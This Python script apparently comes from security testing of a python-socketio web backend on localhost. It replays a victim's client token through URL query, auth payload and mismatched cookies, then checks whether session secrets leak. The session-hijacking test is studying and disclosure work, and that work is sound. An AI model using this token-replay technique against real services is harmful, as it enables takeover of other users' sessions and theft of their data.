"""Raw python-socketio client presenting a victim's client token (venv $SB/envs/sessions-sio).

usage: python sio_steal.py <backend_http e.g. http://localhost:8140> <d3_out.json>
Cases: url ?token= only / auth token, no cookie / auth token + another session's cookie /
       positive control auth token + the victim's cookie. Prints per case: new_token?, secret leaked?, count seen.
"""

import asyncio
import json
import sys
import uuid

import httpx
import socketio

BE, D3 = sys.argv[1], sys.argv[2]
d = json.load(open(D3))
TOKA, SECRET = d["tokenA"], d["secret"]
CK = d["cookiesA"][0] if d["cookiesA"] else {"name": "none", "value": ""}  # off mode issues no cookie
connect_auth = json.loads(d["connect_frames"][0].split(",", 1)[1])


async def case(name, url_query="", auth_token=None, cookie=None, send_auth=True):
    sio = socketio.AsyncClient(reconnection=False)
    got = {"events": [], "new_token": None, "session_token": False, "raw": []}

    @sio.on("event", namespace="/_event")
    async def on_event(data):
        got["events"].append(data)

    @sio.on("new_token", namespace="/_event")
    async def on_new(data):
        got["new_token"] = data

    @sio.on("session_token", namespace="/_event")
    async def on_sess(data):
        got["session_token"] = True

    auth = dict(connect_auth, page=str(uuid.uuid4()))
    auth["token"] = auth_token or ""
    headers = {"Origin": "http://localhost:3140"}
    if cookie:
        headers["Cookie"] = cookie
    err = None
    try:
        await sio.connect(
            BE + url_query,
            socketio_path="/_event",
            namespaces=["/_event"],
            transports=["websocket"],
            headers=headers,
            auth=auth if send_auth else None,
            wait_timeout=10,
        )
        await asyncio.sleep(2.5)
    except Exception as e:  # noqa: BLE001
        err = repr(e)
    finally:
        await sio.disconnect()
    blob = json.dumps(got["events"])
    counts = []
    for ev in got["events"]:
        for sub, vals in (ev.get("delta") or {}).items():
            for k, v in vals.items():
                if k.startswith("count"):
                    counts.append(v)
    print(
        f"{name}: connect_err={err} new_token={'yes' if got['new_token'] else 'no'}"
        f" new_token==A:{got['new_token'] == TOKA} session_token_emitted={got['session_token']}"
        f" secret_leaked={SECRET in blob} tokenA_in_frames={TOKA in blob} counts_seen={counts} n_events={len(got['events'])}"
    )


async def main():
    async with httpx.AsyncClient() as h:
        r = await h.post(BE + "/_reflex/session", json={}, headers={"Origin": "http://localhost:3140"})
        other_cookie = r.headers["set-cookie"].split(";", 1)[0]
        print("POST /_reflex/session {} ->", r.status_code, r.text)
    await case("1 url ?token= only, no auth, no cookie", url_query=f"?token={TOKA}", send_auth=False)
    await case("1b url ?token= + auth without token, no cookie", url_query=f"?token={TOKA}")
    await case("2 auth token, no cookie", auth_token=TOKA)
    await case("3 auth token + another session's cookie", auth_token=TOKA, cookie=other_cookie)
    await case("4 CONTROL auth token + victim cookie", auth_token=TOKA, cookie=f"{CK['name']}={CK['value']}")


asyncio.run(main())
